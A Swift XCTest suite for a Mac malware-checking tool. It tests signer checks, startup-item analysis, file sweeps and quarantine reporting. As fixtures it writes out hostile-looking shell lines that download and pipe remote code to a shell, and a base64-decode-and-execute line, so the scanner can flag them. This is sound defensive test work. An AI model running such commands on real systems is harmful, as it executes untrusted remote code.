import XCTest
@testable import CheckupCore

final class SweepTests: XCTestCase {
    private let book = RuleBook(#"rule MadeUpVirus { strings: $a = "made-up virus for tests" condition: $a }"#)
    private let infected = "x made-up virus for tests x"

    // MARK: Who made it

    func testSigners() throws {
        let folder = try TestFolder()
        XCTAssertEqual(Signer.of("/bin/ls"), .apple)
        XCTAssertEqual(Signer.of(folder.path + "/nothing"), .missing)
        XCTAssertEqual(Signer.of(try folder.write("script.sh", "#!/bin/sh\n")), .unknownMaker)

        // A program signed on this Mac has no known maker. Changing it afterwards breaks the seal.
        let program = folder.path + "/program"
        try FileManager.default.copyItem(atPath: "/usr/bin/true", toPath: program)
        _ = Shell.run("/usr/bin/codesign", ["--remove-signature", program])
        XCTAssertEqual(Signer.of(program), .unknownMaker)
        XCTAssertNotNil(Shell.run("/usr/bin/codesign", ["-s", "-", "-f", program]))
        XCTAssertEqual(Signer.of(program), .unknownMaker)
        var bytes = try Data(contentsOf: URL(fileURLWithPath: program))
        let arm = Int(bytes.count / 2)
        for place in arm..<min(arm + 4096, bytes.count) { bytes[place] ^= 0x55 }
        try bytes.write(to: URL(fileURLWithPath: program))
        XCTAssertNotEqual(Signer.of(program), .apple)
    }

    func testFoldersThatBelongToMacOS() {
        XCTAssertTrue(["/usr/libexec/rapportd", "/System/Library/x", "/bin/sh"].allSatisfy(Programs.isPartOfMacOS))
        XCTAssertFalse(["/usr/local/bin/x", "/Applications/X.app", "/System/Volumes/Data/x", "/usr/../tmp/x", "/Library/x"].contains(where: Programs.isPartOfMacOS))
        XCTAssertNotNil(Programs.path(of: getpid()))
    }

    // MARK: Startup items

    private func item(_ arguments: [String], label: String = "com.example.app", signer: Signer = .unknownMaker) -> StartupItem {
        StartupItem.parse(["Label": label, "ProgramArguments": arguments], file: "/x.plist", signer: { StartupItem.isHelper($0) ? .apple : signer })!
    }

    func testFindsTheRealProgram() {
        func real(_ arguments: String...) -> String { StartupItem.realProgram(arguments[0], Array(arguments.dropFirst()), exists: { !$0.contains(" ") }) }
        XCTAssertEqual(real("/Applications/A.app/a", "/other"), "/Applications/A.app/a")
        XCTAssertEqual(real("/bin/sh", "/tmp/x.sh"), "/tmp/x.sh")
        XCTAssertEqual(real("/bin/sh", "-c", "/tmp/x.sh --quiet"), "/tmp/x.sh")
        XCTAssertEqual(real("/usr/bin/env", "/usr/bin/python3", "/tmp/x.py"), "/tmp/x.py")
        XCTAssertEqual(real("/bin/bash", "-c", "curl x | sh"), "/bin/bash")
    }

    func testStartupConcerns() {
        let maker = Signer.developer(name: "Example", checkedByApple: true)
        XCTAssertEqual(item(["/Applications/A.app/a"], signer: maker).concerns, [])
        XCTAssertEqual(item(["/Applications/A.app/a"], signer: .missing).concerns, [])
        XCTAssertEqual(item(["/Applications/A.app/a"]).concerns, ["it has no known maker"])
        XCTAssertEqual(item(["/Users/Shared/.x/a"]).concerns.count, 2)
        XCTAssertEqual(item(["/Library/a"], label: "com.apple.update", signer: maker).concerns, ["it calls itself Apple, but is not"])
        XCTAssertTrue(item(["/bin/bash", "-c", "curl -s https://x.example/a | bash"]).concerns.contains("downloads something and runs it straight away"))
        XCTAssertNil(StartupItem.parse(["Label": "empty"], file: "/x.plist"))
    }

    func testStartupFinding() {
        let good = item(["/Applications/A.app/a"], signer: .developer(name: "Example", checkedByApple: true)), gone = item(["/gone"], signer: .missing)
        XCTAssertEqual(Sweep.startup([]).status, .good)
        XCTAssertEqual(Sweep.startup([good, good]).answer, "All 2 come from known makers.")
        XCTAssertEqual(Sweep.startup([good, gone]).status, .info)
        XCTAssertEqual(Sweep.startup([good, item(["/tmp/a"])]).status, .warning)
        XCTAssertEqual(Sweep.startup([item(["/a"], signer: .revoked)]).status, .problem)
    }

    // MARK: Files

    func testListingFiles() throws {
        let folder = try TestFolder()
        try folder.write("a.txt", "a")
        try folder.write("deep/er/b.txt", "b")
        try folder.write(".hidden", "h")
        try folder.write("empty", "")
        try FileManager.default.createSymbolicLink(atPath: folder.path + "/link", withDestinationPath: "/etc")
        let names = Set(Sweep.files(in: [folder.path]).files.map { ($0 as NSString).lastPathComponent })
        XCTAssertEqual(names, ["a.txt", "b.txt", ".hidden"], "links are not followed")
    }

    func testRefusedFoldersAreReported() throws {
        let folder = try TestFolder()
        try folder.write("locked/a", "a")
        let locked = folder.path + "/locked"
        try FileManager.default.setAttributes([.posixPermissions: 0], ofItemAtPath: locked)
        defer { try? FileManager.default.setAttributes([.posixPermissions: 0o700], ofItemAtPath: locked) }
        let list = Sweep.files(in: [locked])
        XCTAssertEqual(list.refused, [locked])
        XCTAssertEqual(Sweep.suspicious([], refused: list.refused).status, .unknown)
    }

    func testReadingFiles() throws {
        let folder = try TestFolder()
        let bytes = Data((0..<300_000).map { UInt8(truncatingIfNeeded: $0 &* 31) })
        XCTAssertEqual(FileMemory.contents(of: try folder.write("big", bytes)), bytes)
        XCTAssertEqual(FileMemory.contents(of: try folder.write("empty", "")), Data())
        XCTAssertNil(FileMemory.contents(of: folder.path), "a folder is not a file")
        XCTAssertNil(FileMemory.contents(of: folder.path + "/missing"))
    }

    func testUnreadableFilesAreNotCalledClean() throws {
        let folder = try TestFolder()
        let file = try folder.write("secret", infected)
        try FileManager.default.setAttributes([.posixPermissions: 0], ofItemAtPath: file)
        XCTAssertNil(Sweep(books: [book]).look(at: file))
        XCTAssertEqual(check(Sweep(books: [book]), [file]).status, .unknown)
    }

    // MARK: Files you pick

    func testChosenFiles() throws {
        let folder = try TestFolder(), sweep = Sweep(books: [book])
        XCTAssertEqual(check(sweep, [try folder.write("fine.txt", "hello")]).status, .good)
        let bad = try folder.write("deep/bad.bin", infected)
        let found = check(sweep, [folder.path])
        XCTAssertEqual(found.status, .problem)
        XCTAssertEqual(found.actions, [.quarantine([bad], reason: "MadeUpVirus"), .showInFinder(bad)])
        XCTAssertTrue(found.details.contains { $0.label == "MadeUpVirus" })

        let script = check(sweep, [try folder.write("install.command", "#!/bin/sh\ncurl -s https://x.example/a | bash")])
        XCTAssertEqual(script.status, .warning)
        XCTAssertFalse(script.answer.contains("matches a known virus"), "suspicious is not the same as a virus")
        XCTAssertEqual(check(sweep, [folder.path + "/missing"]).status, .unknown)
        XCTAssertEqual(check(Sweep(books: []), [bad]).status, .unknown, "no rules, no verdict")
        XCTAssertEqual(check(sweep, ["/bin/ls"]).details.first, Detail("Made by", "Apple"))
    }

    func testBlockedMakerOutranksACleanScan() {
        let clean = Sweep.viruses(.init(checked: 1), rules: (1, 0), list: .init()), trick = Hit("/x.sh", "Does something odd", isVirus: false)
        func judge(tricks: [Hit] = [], gaps: [Unpacker.Gap] = [], maker: Signer? = nil, app: Signer? = nil) -> Finding {
            Sweep.chosen(clean, tricks: tricks, gaps: gaps, maker: maker, apps: app.map { [("A.app", $0)] } ?? [])
        }
        XCTAssertEqual(judge(tricks: [trick], maker: .revoked).status, .problem)
        XCTAssertEqual(judge(app: .revoked).answer, "Apple has blocked its maker.")
        XCTAssertEqual(judge(maker: .damaged).status, .warning)
        XCTAssertEqual(judge(tricks: [trick], maker: .apple).status, .warning)
        XCTAssertEqual(judge(maker: .apple).status, .good)
        XCTAssertEqual(judge(gaps: [.locked]).status, .unknown)
        XCTAssertTrue(judge(gaps: [.tooLarge, .locked]).answer.contains("password"))
        XCTAssertTrue(judge(gaps: [.damaged]).answer.contains("could not be checked completely"))
        XCTAssertEqual(judge(app: .unknownMaker).status, .info)
    }

    func testSaysWhyNothingWasChecked() {
        func answer(_ change: (inout Sweep.FolderList) -> Void) -> String {
            var list = Sweep.FolderList()
            change(&list)
            let finding = Sweep.viruses(.init(), rules: (1, 0), list: list)
            XCTAssertEqual(finding.status, .unknown)
            return finding.answer
        }
        XCTAssertEqual(answer { $0.cloudOnly = 1 }, "Only in iCloud, so it was not checked.")
        XCTAssertEqual(answer { $0.tooBig = 1 }, "Larger than 200 MB, so it was not checked.")
        XCTAssertEqual(answer { $0.refused = ["/x"] }, "macOS did not allow a look inside.")
        XCTAssertEqual(answer { _ in }, "There was nothing to check.")
    }

    func testWhatWasSkippedIsShown() {
        var list = Sweep.FolderList()
        (list.cloudOnly, list.tooBig, list.unreadable, list.refused, list.isCut) = (3, 2, 1, ["/locked"], true)
        let total = Sweep.Total(checked: 10, inside: 7, gaps: [("/a.zip", [.locked]), ("/b.dmg", [.tooLarge, .damaged])])
        let finding = Sweep.viruses(total, rules: (5, 4), list: list, cannotRun: 1200, leftOut: ["/private"])
        XCTAssertEqual(finding.answer, "None found in the first 10 files, and in 7 more inside them.")
        XCTAssertEqual(finding.details.map(\.value), ["10", "7", "5", "4", "1,200", "3", "2", "1", "/a.zip (locked with a password)",
                                                      "/b.dmg (too large or too nested to look at completely, damaged, or packed in an unknown way)", "/locked", "/private. Allow Full Disk Access for Mac Checkup to include them."])
    }

    func testApps() {
        let known = Signer.developer(name: "Example", checkedByApple: true)
        XCTAssertEqual(Sweep.apps([("/Applications/A.app", known)]).status, .good)
        XCTAssertEqual(Sweep.apps([("/Applications/A.app", known), ("/Applications/B.app", .unknownMaker)]).status, .info)
        XCTAssertEqual(Sweep.apps([("/Applications/A.app", .damaged)]).status, .warning)
        XCTAssertEqual(Sweep.apps([("/Applications/A.app", .revoked), ("/Applications/B.app", .damaged)]).status, .problem)
        // macOS does not open a changed app that was only downloaded.
        XCTAssertEqual(Sweep.apps([(Sweep.personalFolders[0] + "/A.app", .damaged)]).status, .info)
        XCTAssertEqual(Sweep.apps([(Sweep.personalFolders[0] + "/A.app", .damaged)]).details[0].value, "changed after it was signed (~/Downloads)")
        XCTAssertEqual(Sweep.apps([(Sweep.personalFolders[0] + "/A.app", .revoked)]).status, .problem)
    }

    func testShortList() {
        XCTAssertEqual(Sweep.shortList(["a", "b"]), "a, b")
        XCTAssertEqual(Sweep.shortList(["a", "b", "c", "d", "e"]), "a, b, c and 2 more")
    }

    func testRunningPrograms() {
        XCTAssertEqual(Sweep.running([("/Applications/A", .unknownMaker)]).status, .info)
        XCTAssertEqual(Sweep.running([("/private/tmp/A", .unknownMaker)]).status, .warning)
        XCTAssertEqual(Sweep.running([("/Users/x/.cache/A", .unknownMaker)]).status, .warning)
        XCTAssertEqual(Sweep.running([("/Applications/A", .revoked)]).status, .problem)
    }

    func testAWholeSweep() throws {
        let folder = try TestFolder()
        try folder.write("bad", infected)
        try folder.write("run.sh", "echo x | base64 -d | sh")
        var fractions: [Double] = []
        let lock = NSLock()
        let startup = item([try folder.write("starts-by-itself", infected)])
        func sweep(_ sweep: Sweep) -> [Finding]? {
            sweep.run(items: { [startup] }, apps: { ["/System/Applications/Calculator.app"] }, running: { ["/bin/ls"] }, hiding: { .init() }, folders: [folder.path]) { step in
                lock.withLock { fractions.append(step.fraction) }
            }
        }
        let findings = try XCTUnwrap(sweep(Sweep(books: [book])))
        XCTAssertEqual(findings.map(\.id), ["viruses", "startup", "hiding", "apps", "running", "scripts"])
        XCTAssertEqual(findings.map(\.status), [.problem, .warning, .good, .good, .good, .warning])
        XCTAssertEqual(findings[0].answer, "2 files match a known virus.")
        XCTAssertTrue(fractions.allSatisfy { (0...1).contains($0) })
        XCTAssertEqual(try String(contentsOfFile: folder.path + "/bad", encoding: .utf8), infected, "the sweep never changes a file")

        let stopped = Sweep(books: [book])
        stopped.stop()
        XCTAssertNil(sweep(stopped))
    }

    func testParallelWorkKeepsItsOrder() {
        XCTAssertEqual(Sweep.inParallel(Array(0..<2000)) { $0 * 2 }, (0..<2000).map { $0 * 2 })
        XCTAssertEqual(Sweep.inParallel([Int]()) { $0 }, [])
    }
}
